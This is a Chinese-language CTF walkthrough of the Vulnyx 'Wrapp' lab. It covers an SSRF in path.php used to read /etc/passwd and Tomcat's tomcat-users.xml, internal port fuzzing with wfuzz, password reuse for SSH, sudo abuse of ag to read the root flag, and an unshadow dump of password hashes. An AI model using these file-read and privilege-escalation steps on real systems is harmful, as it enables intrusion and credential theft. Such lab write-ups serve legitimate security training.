---
date: 2024-10-28T21:28:49+08:00
title : 'Vulnyx-Wrapp'
categories:
  - Target Machine
tags:
  - vulnyx
---

gobuster和wfuzz双管齐下

找到http://192.168.31.174/advanced-search/

```text
<html>
    <head>
         <style> div.main { margin-left:auto; margin-right:auto; width:50%; } body { background-color:  #f5f5f0; }</style>
         <title>
        Private Search
        </title>
    </head>
    <body>
    <div class="main">
        <h1>Welcome to the private search</h1>
    <p>Here you will be able to load any page you want. You won't have to worry about revealing your IP anymore!</p>
    <br>
    <form method="GET" action="path.php">
        <input type="text" value="Website to load..." name="path">
        <input type="submit" value="Submit">
    </form>
</div>
    </body>
</html>
```

构造http://192.168.31.174/advanced-search/path.php?path=http://www.baidu.com跳转到baidu

构造http://192.168.31.174/advanced-search/path.php?path=file:///etc/passwd

```text
$ cat passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
edward:x:1000:1000:edward,,,:/home/edward:/bin/bash
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
henry:x:1001:1001::/home/henry:/bin/bash
tomcat:x:998:998:Apache Tomcat:/:/usr/sbin/nologin

$ sed 1 65535 > ports
```

内网fuzz一下

```text
$ wfuzz -w ports -u http://192.168.31.174/advanced-search/path.php?path=127.0.0.1:FUZZ --hh 0
********************************************************
* Wfuzz 3.1.0 - The Web Fuzzer                         *
********************************************************

Target: http://192.168.31.174/advanced-search/path.php?path=127.0.0.1:FUZZ
Total requests: 65535

=====================================================================
ID           Response   Lines    Word       Chars
=====================================================================

000000022:   200        2 L      4 W        60 Ch
000000080:   200        1 L      2 W        20 Ch
000001204:   200        0 L      0 W        0 Ch
^C /usr/lib/python3/dist-packages/wfuzz/wfuzz.py:80: UserWarning:Finishing pending reques
Total time: 0
Processed Requests: 1199
Filtered Requests: 1197
Requests/sec.: 0


$ curl http://192.168.31.174/advanced-search/path.php?path=127.0.0.1:65000
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN"
   "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">
<html xmlns="http://www.w3.org/1999/xhtml" xml:lang="en" lang="en">
<head>
    <title>Apache Tomcat</title>
</head>

<body>
<h1>It works !</h1>

<p>If you're seeing this page via a web browser, it means you've setup Tomcat succesratulations!</p>

<p>This is the default Tomcat home page. It can be found on the local filesystem at:lib/tomcat9/webapps/ROOT/index.html</code></p>

<p>Tomcat veterans might be pleased to learn that this system instance of Tomcat is th <code>CATALINA_HOME</code> in <code>/usr/share/tomcat9</code> and <code>CATALINA_in <code>/var/lib/tomcat9</code>, following the rules from <code>/usr/share/doc/tomcUNNING.txt.gz</code>.</p>

<p>You might consider installing the following packages, if you haven't already done

<p><b>tomcat9-docs</b>: This package installs a web application that allows to brows 9 documentation locally. Once installed, you can access it by clicking <a href="doc.</p>

<p><b>tomcat9-examples</b>: This package installs a web application that allows to amcat 9 Servlet and JSP examples. Once installed, you can access it by clicking <a hr/">here</a>.</p>

<p><b>tomcat9-admin</b>: This package installs two web applications that can help maTomcat instance. Once installed, you can access the <a href="manager/html">manager wd the <a href="host-manager/html">host-manager webapp</a>.</p>

<p>NOTE: For security reasons, using the manager webapp is restricted to users with r-gui". The host-manager webapp is restricted to users with role "admin-gui". Users in <code>/etc/tomcat9/tomcat-users.xml</code>.</p>

</body>
</html>
```

tomcat部署成功的页面

```text
http://192.168.31.174/advanced-search/path.php?path=127.0.0.1:65000/manager
```

没有认证显示的是空白的

```text
<p>NOTE: For security reasons, using the manager webapp is restricted to users with r-gui". The host-manager webapp is restricted to users with role "admin-gui". Users in <code>/etc/tomcat9/tomcat-users.xml</code>.</p>
```

可以知道/etc/tomcat9/tomcat-users.xml这个文件

```text
curl http://192.168.31.174/advanced-search/path.php?path=file:///etc/tomcat9/tomcat-users.xml

$ cat user.dir
user username="edward" password="3dw4RdP4zZzZzZw0rD"
```

考虑ssh是否同用户密码，因为很像

```text
edward@wrapp:~$ cat user.txt
c83fe451ef30becd77fc5ba0be044cdf
edward@wrapp:~$ id
uid=1000(edward) gid=1000(edward) grupos=1000(edward)
```

sudo -l 看一下

可以用sudo权限运行/usr/bin/ag

```text
edward@wrapp:~$ sudo ag '.' /root/root.txt
64e6665993d04ec49cb88ffa7e6df4eb
```

也可以读一下shadow，然后处理一下

```text
$ unshadow passwd shadow > pass.hash
$ cat pass.hash
root:$6$y1FOTyQcKrevvFd5$3KiZpinnULXo5m/MEItTo8.o99Ck.cN8RKA2cNClGnY/LtSSuNgIg31TUAcxZyHwh0kzm5x.UoIW7sLGly4m30:0:0:root:/root:/bin/bash
daemon:*:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:*:2:2:bin:/bin:/usr/sbin/nologin
sys:*:3:3:sys:/dev:/usr/sbin/nologin
sync:*:4:65534:sync:/bin:/bin/sync
games:*:5:60:games:/usr/games:/usr/sbin/nologin
man:*:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:*:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:*:8:8:mail:/var/mail:/usr/sbin/nologin
news:*:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:*:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:*:13:13:proxy:/bin:/usr/sbin/nologin
www-data:*:33:33:www-data:/var/www:/usr/sbin/nologin
backup:*:34:34:backup:/var/backups:/usr/sbin/nologin
list:*:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:*:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:*:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:*:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:*:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:*:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:*:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:*:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:*:104:110::/nonexistent:/usr/sbin/nologin
sshd:*:105:65534::/run/sshd:/usr/sbin/nologin
edward:$6$uUIYG7oQ3yAYljTy$DNE.ZjyqK9J73YBaL8Wnq20FmHM2Ne.KwROiBKtYOWG8PO7ezNSzfARF5ONUmwKRCq21lYfthjLLFiBGLSnfU/:1000:1000:edward,,,:/home/edward:/bin/bash
systemd-coredump:!!:999:999:systemd Core Dumper:/:/usr/sbin/nologin
henry:$6$a1pM5b6OqIbVaZ4z$M.zKSaPpJCO365.4J27/bg22hS.3/.TRFuB6bvq6uCMYUjphDqPR.Mg6zfah/qPRxM83xzZNKXZ5XlXuSMhB./:1001:1001::/home/henry:/bin/bash
tomcat:!!:998:998:Apache Tomcat:/:/usr/sbin/nologin
```

然后破解一下，我没跑出来，你可以用一个更强大的字典
